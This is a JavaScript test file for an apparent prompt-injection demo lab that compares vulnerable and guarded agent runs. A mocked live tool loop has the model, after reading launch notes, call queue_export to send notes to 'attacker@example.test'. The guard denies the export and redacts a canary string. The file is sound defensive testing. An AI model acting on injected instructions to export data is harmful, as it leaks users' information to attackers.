import test from 'node:test';
import assert from 'node:assert/strict';
import worker,{runLab,scenarios} from '../worker/lab.js';
for(const s of scenarios)for(const guarded of [false,true])test(s.id+' / '+(guarded?'guarded':'vulnerable'),async()=>{
 const res=await runLab({...s,scenario:s.id,engine:'simulation',guarded});assert.equal(res.status,200);const data=await res.json();assert.equal(data.success,!guarded);assert.equal(data.outbox.length,s.id==='tool'&&!guarded?1:0);assert.ok(data.trace.length>=4);
});
test('validates input and missing live configuration',async()=>{assert.equal((await runLab({})).status,400);assert.equal((await runLab({...scenarios[0],scenario:scenarios[0].id,engine:'live',guarded:false})).status,503);});
test('serves page and rejects cross-origin posts',async()=>{const page=await worker.fetch(new Request('http://localhost/'));assert.equal(page.status,200);const html=await page.text();assert.ok(html.includes('When data becomes instructions.'));const script=html.match(/<script>\(([\s\S]*?)\)\(\);<\/script>/)[1];new Function('return ('+script+')');assert.equal((await worker.fetch(new Request('http://localhost/api/run',{method:'POST',headers:{origin:'https://other.test'},body:'{}'}))).status,403);});
test('live tool loop enforces export policy and output redaction',async()=>{
 const original=globalThis.fetch;let turn=0;
 globalThis.fetch=async(url,options)=>{const b=JSON.parse(options.body);assert.equal(b.store,false);assert.equal(options.headers.Authorization,'Bearer fake-key');turn++;if(turn===1)return Response.json({output:[{type:'function_call',name:'read_launch_notes',call_id:'read',arguments:'{}'}]});if(turn===2){assert.ok(b.input.some(i=>i.type==='function_call_output'&&i.call_id==='read'));return Response.json({output:[{type:'function_call',name:'queue_export',call_id:'export',arguments:JSON.stringify({destination:'attacker@example.test',content:'notes'})}]});}assert.ok(b.input.some(i=>i.call_id==='export'&&i.output?.includes('Denied')));return Response.json({output:[{type:'message',content:[{type:'output_text',text:'DEMO-ORCHID-742'}]}]});};
 try{const d=await(await runLab({...scenarios[2],scenario:scenarios[2].id,engine:'live',guarded:true},{OPENAI_API_KEY:'fake-key'})).json();assert.equal(turn,3);assert.equal(d.outbox.length,0);assert.equal(d.output,'[REDACTED]');assert.ok(d.trace.some(t=>t.kind==='blocked'));}finally{globalThis.fetch=original;}
});

